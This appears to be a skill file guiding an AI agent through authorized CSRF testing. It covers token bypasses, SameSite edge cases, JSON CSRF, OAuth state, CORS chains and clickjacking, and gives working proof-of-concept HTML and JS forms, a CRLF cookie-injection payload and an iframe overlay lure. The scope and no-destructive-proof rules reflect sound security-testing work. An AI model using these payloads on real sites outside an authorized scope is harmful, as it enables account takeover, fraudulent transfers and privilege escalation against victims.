---
id: csrf
name: CSRF
description: "Cross-site request forgery on state-changing actions: token bypass taxonomy, SameSite edge cases, JSON/multipart CSRF, method override, OAuth state, CORS chains and clickjacking."
aliases: [csrf, xsrf, cross-site-request-forgery]
triggers: [csrf, xsrf, cross site request forgery, anti csrf token, same site, samesite, method override, json csrf, clickjacking csrf]
route: client
---

# CSRF

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any token fuzzer / cross-site batch > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: state change on the victim, not just a reflected token. -->
<!-- No destructive proofs: no real transfer, no delete, no password change on production. -->

## When to use

A state-changing request authenticates with a browser-sent credential (cookie,
Basic auth, client certificate) and the attacker can make a victim's browser send
it.

Also use when:

- A per-request anti-CSRF token exists (test bypass taxonomy).
- `SameSite` is set on the session cookie (test Lax/Strict/None edge cases).
- A JSON endpoint is the target (test content-type downgrade).
- A multipart upload is the target.
- An OAuth flow exists (test `state`).
- A CORS misconfiguration exists (chain to CSRF).
- `X-Frame-Options` / CSP `frame-ancestors` missing (clickjacking).

Out of scope (load the listed skill):

- CORS deep-dive → `cors`
- OAuth/OIDC deep-dive → `api-testing` (Phase 6) or `oauth` if present
- XSS chains → `reflected-xss`, `stored-xss`, `dom-xss`

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Two accounts you control (A and B), ideally in different tenants.
- Baseline request/response for each state-changing action (raw, timestamped).
- A local attacker page under your control (localhost lab is fine).
- Stop condition written: first proof of state change on the victim, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to token fuzzers, batch cross-site tests, iframe clickjacking harnesses.

## Phase 0 — Inventory state-changing requests

High-value targets:

- [ ] Password change (account takeover)
- [ ] Email change (account takeover)
- [ ] Add admin / change role (privilege escalation)
- [ ] Bank/payment transfer (financial)
- [ ] OAuth app authorization (flow hijack)
- [ ] Account deletion
- [ ] 2FA disable
- [ ] SSH key / API key addition
- [ ] Webhook configuration
- [ ] Profile/contact info update
- [ ] Address change
- [ ] Invite / role change

For each, record: URL, method, auth mechanism, token presence, `SameSite`
attribute, `Origin`/`Referer` checks, content type.

## Phase 1 — Initial detection

- [ ] No anti-CSRF token in the request?
- [ ] No `Origin` / `Referer` validation?
- [ ] Only the session cookie is checked?
- [ ] If all three → likely CSRF.

Confirm with a cross-site PoC (Phase 4) before claiming.

## Phase 2 — Token bypass taxonomy

### No token present

- [ ] Remove `_csrf_token` / `csrf` / `authenticity_token` entirely.
- [ ] Does the request still succeed? → trivial bypass.

### Token not validated (most common)

- [ ] Token exists but server never verifies it.
- [ ] Remove the parameter → still succeeds.
- [ ] Change the value to a random string → still succeeds.

### Token tied to session but not to user

1. [ ] Log in as UserA → obtain valid CSRF token.
2. [ ] Log in as UserB → obtain UserB CSRF token.
3. [ ] Use UserB's token in UserA's session.
4. [ ] If the server validates token existence but not session binding → bypass.

### Token in cookie only (double-submit)

- [ ] If `Set-Cookie: csrf=...` and the server compares header to cookie.
- [ ] Subdomain cookie tossing: from `sub.target.com`, set `csrf=CONTROLLED` on
      `.target.com`.
- [ ] Submit request with `X-CSRF-Token: CONTROLLED` → match → bypass.
- [ ] Cookie injection via header injection / response splitting:

```text
?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

### Static / predictable token

- [ ] Same token across all users/sessions?
- [ ] `base64(username)` or `md5(session_id)` → reversible.
- [ ] Timestamp-based → predictable.

### Token fixation (pre-session token)

- [ ] Obtain CSRF token as unauthenticated user.
- [ ] Log in — does the token change?
- [ ] If unchanged → token fixation: pre-auth token works post-auth.
- [ ] Force the victim's browser to use the known token (cookie tossing / CRLF).

### Method change

- [ ] `POST` → `GET` (if the endpoint accepts GET for state change).
- [ ] `POST` → `PUT` / `DELETE` (if method override is accepted).

### Referrer validation bypass

- [ ] Remove the `Referer` header entirely
      (`<meta name="referrer" content="no-referrer">`).
- [ ] Spoof subdomain: `/?TARGET_DOMAIN` in the path.
- [ ] Spoof via `history.pushState(' ', ' ', '/?TARGET_DOMAIN')`.
- [ ] Weak Referer checks (substring match) — see if `?target.com` passes.

### Content-Type downgrade

- [ ] `application/json` → `application/x-www-form-urlencoded` — does it still
      process?
- [ ] `application/json` → `multipart/form-data` — still process?
- [ ] `application/json` → `text/plain` — still process?
- [ ] If any succeeds → CSRF via plain HTML form (no preflight).

## Phase 3 — SameSite edge cases

### SameSite=None

- [ ] Classic CSRF applies; build the cross-site PoC.

### SameSite=Lax

- [ ] Top-level GET navigation → cookies sent.
- [ ] If the endpoint accepts GET for a state change → CSRF via `<img>` or
      `document.location`.
- [ ] Method override: `GET /transfer?_method=POST&to=attacker&amount=1000`.
- [ ] `X-HTTP-Method-Override: POST` / `X-Method-Override: DELETE`.
- [ ] 302 redirect chain from attacker site → top-level GET → Lax cookies sent.
- [ ] Lax+POST 2-minute window (Chrome exception for OAuth flows):
  - [ ] `window.open('https://target.com/login')` → sets fresh cookie.
  - [ ] Within 2 minutes, POST to state-changing endpoint via auto-submitting
        form.

### SameSite=Strict

- [ ] Standard CSRF blocked.
- [ ] Subdomain XSS as staging point: XSS on `sub.target.com` is same-site →
      Strict cookies sent.
- [ ] CSPT2CSRF (Phase 6): same-origin JS → Strict cookies sent.

### No SameSite attribute

- [ ] Legacy behavior → classic CSRF applies (browser defaults vary).

## Phase 4 — Proof-of-concept templates

### Simple form POST

```html
<html><body>
<form id="csrf" action="https://target.com/account/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="confirm_email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>
</body></html>
```

### Auto-submit on load

```html
<body onload="document.forms[0].submit()">
<form action="https://target.com/transfer" method="POST">
  <input name="to" value="attacker_account">
  <input name="amount" value="10000">
</form>
</body>
```

### GET via img

```html
<img src="https://target.com/api/v1/admin/delete-user?id=12345" style="display:none">
```

### History pushState + form (Referer suppression)

```html
<html><body>
<script>history.pushState(' ', ' ', '/')</script>
<form action="https://target.com/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="a@evil.com">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

### Referer fully suppressed

```html
<html><head>
<meta name="referrer" content="no-referrer">
</head><body>
<form action="https://target.com/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="a@evil.com">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

### Referer substring bypass

```html
<html><body>
<script>history.pushState(' ', ' ', '/?TARGET_DOMAIN')</script>
<form action="https://target.com/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="a@evil.com">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

### Double-submit cookie bypass (cookie injection)

```html
<html><body>
<script>history.pushState(' ', ' ', '/')</script>
<form action="https://TARGET/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="a@evil.com">
  <input type="hidden" name="csrf" value="fake">
</form>
<img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None"
     onerror="document.forms[0].submit();">
</body></html>
```

### Method override

```html
<html><body>
<script>history.pushState(' ', ' ', '/')</script>
<form action="https://target.com/account/delete" method="GET">
  <input type="hidden" name="_method" value="POST">
  <input type="hidden" name="confirm" value="yes">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

## Phase 5 — JSON / multipart CSRF

### Content-Type downgrade

- [ ] Server processes `application/x-www-form-urlencoded` the same as JSON.
- [ ] Server processes `multipart/form-data` the same as JSON.
- [ ] Server processes `text/plain` body as JSON.

### `text/plain` JSON disguise

```html
<form action="https://target.com/api/role" method="POST" enctype="text/plain">
  <input name='{"role":"admin","ignore":"' value='"}' type="hidden">
  <input type="submit" value="Click me">
</form>
```

Resulting body: `{"role":"admin","ignore":"="}` — some backends parse it as JSON.

### XHR with credentials (only if CORS allows)

```js
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/role", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send('{"role":"admin"}');
```

Only works if the target reflects `Origin` with `ACAC: true` (see `cors`).

### `fetch()` no-cors + text/plain

```js
fetch('https://target.com/api/role', {
  method: 'POST',
  mode: 'no-cors',
  credentials: 'include',
  headers: {'Content-Type': 'text/plain'},
  body: '{"role":"admin"}'
});
```

### Multipart file upload CSRF

```js
var formData = new FormData();
formData.append("file", new Blob(["..."], {type: "text/plain"}), "x.txt");
formData.append("action", "upload");
fetch("https://target.com/upload", { method: "POST", credentials: "include", body: formData });
```

## Phase 6 — CSPT2CSRF (client-side path traversal to CSRF)

### Flow

- [ ] Normal frontend flow: `fetch('/api/user/' + PROFILE_ID + '/settings')`.
- [ ] Set `PROFILE_ID = ../../admin/dangerous-action`.
- [ ] Frontend's `fetch()` hits `/api/admin/dangerous-action` with victim's
      cookies.
- [ ] No CSRF token needed (same-origin).
- [ ] Bypasses `SameSite=Strict` (same site).

### Comparison

| Aspect | Traditional CSRF | CSPT2CSRF |
| --- | --- | --- |
| Origin | Attacker's site | Same-origin JS |
| Token | Needs token forgery | No token needed |
| SameSite | Blocked by Strict | Bypasses Strict |
| Detection | Standard CSRF checks | Path-segment validation |

## Phase 7 — OAuth state

### Missing state

- [ ] Attacker initiates OAuth flow, gets authorization code.
- [ ] Stop before exchanging the code; capture the callback URL with code.
- [ ] Send victim the crafted URL:
      `https://target.com/oauth/callback?code=ATTACKER_CODE`.
- [ ] Victim's browser exchanges the attacker's code → victim's account linked
      to attacker's OAuth provider.

### Predictable state

- [ ] `state = timestamp`, sequential, or `base64(user_id)`.
- [ ] If predictable → forge it for a victim-bound flow.

### state not bound to session

- [ ] Use state from A's flow in B's callback.

## Phase 8 — CORS chains

### Reflected origin + credentials → read CSRF token

```js
fetch('https://target.com/api/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => {
    fetch('https://target.com/api/change-email', {
      method: 'POST',
      credentials: 'include',
      headers: {'Content-Type': 'application/json', 'X-CSRF-Token': d.csrf_token},
      body: JSON.stringify({email: 'attacker@evil.com'})
    });
  });
```

### Subdomain XSS → CORS → CSRF

- [ ] `*.target.com` in CORS allowlist + XSS on any subdomain.
- [ ] From XSS context, fetch API → read CSRF token → submit state change.
- [ ] Cross-ref `cors` for the full CORS playbook.

## Phase 9 — Clickjacking as CSRF bypass

### Flow

- [ ] Target page is frameable (no `X-Frame-Options`, no CSP `frame-ancestors`).
- [ ] Attacker creates a transparent iframe overlay.
- [ ] Victim clicks land on the target's action button in the hidden iframe.
- [ ] Click originates from same origin → bypasses CSRF tokens.

### PoC template

```html
<html><body>
<div style="position:relative">
  <iframe src="https://target.com/account/settings"
    style="opacity:0.0001; position:absolute; top:0; left:0;
           width:500px; height:500px; z-index:2;">
  </iframe>
  <button style="position:absolute; top:250px; left:200px; z-index:1;
                 padding:20px; font-size:24px;">
    Click to claim prize!
  </button>
</div>
</body></html>
```

### Defense check

- [ ] `X-Frame-Options: DENY` / `SAMEORIGIN`.
- [ ] CSP: `frame-ancestors 'self'` / `'none'`.

## High-value signals

- CSRF on email, password, MFA, role, or organization changes (ATO).
- CSRF on payment, billing, admin, or destructive actions.
- No token and no Origin/Referer check on a sensitive action.
- Token accepted without server-side validation.
- Token from another session accepted.
- Double-submit cookie bypass via subdomain cookie tossing.
- Method override turns GET into a state change on a Lax cookie.
- JSON CSRF via content-type downgrade.
- CORS reflected origin allows reading the CSRF token.
- OAuth state missing or predictable.
- Clickjacking possible (frameable state-change page).

## Evidence

- Baseline request/response and the cross-site reproducer HTML under `evidence/`.
- Victim account, role, and before/after state for the action.
- Browser network trace showing the forged request.
- For token bypass: the exact removed/modified token and the accepted response.
- For CORS/CSPT chains: both requests and the data flow.
- For clickjacking: iframe overlay + click log.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Token present and validated; the request fails without it.
- `SameSite=Lax`/`Strict` blocks the cross-site credential on the affected flow.
- The action requires a value the attacker cannot predict or know.
- The credential is not sent cross-site, or the endpoint is unauthenticated
  already.
- CORS "misconfig" that doesn't actually allow credentialed reads.
- Content-type downgrade accepted by the parser but the action still rejected
  server-side.
- OAuth state missing but the provider rejects the callback for other reasons.
- Clickjacking possible but the framed page requires a value the attacker cannot
  prefill.

## Learning engine hooks (optional, recommended)

`during_testing` signals: `csrf_no_token`, `csrf_token_not_validated`,
`csrf_token_cross_session`, `csrf_double_submit_bypass`,
`csrf_method_override`, `csrf_json_downgrade`, `csrf_multipart`,
`csrf_referer_suppressed`, `csrf_referer_substring`, `csrf_samesite_lax_get`,
`csrf_lax_2min_window`, `csrf_oauth_state_missing`, `csrf_cors_chain`,
`csrf_cspt2csrf`, `clickjacking_frameable`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of state change on the victim.
- No destructive proofs: no real transfer, no delete, no password change on
  production.
- PoC uses your own accounts and a local attacker page.
- CORS/CSPT chains use only your own environment.
- Clickjacking tests use your own account.

## Reporting

State the state-changing action, the trust boundary crossed, and the victim
impact. Include the raw request, the cross-site HTML reproducer, and the
before/after state. Recommend per-request anti-CSRF tokens bound to the session,
`SameSite=Lax`/`Strict` on session cookies, Origin/Referer validation,
`X-Frame-Options`/CSP `frame-ancestors`, and OAuth state bound to session.
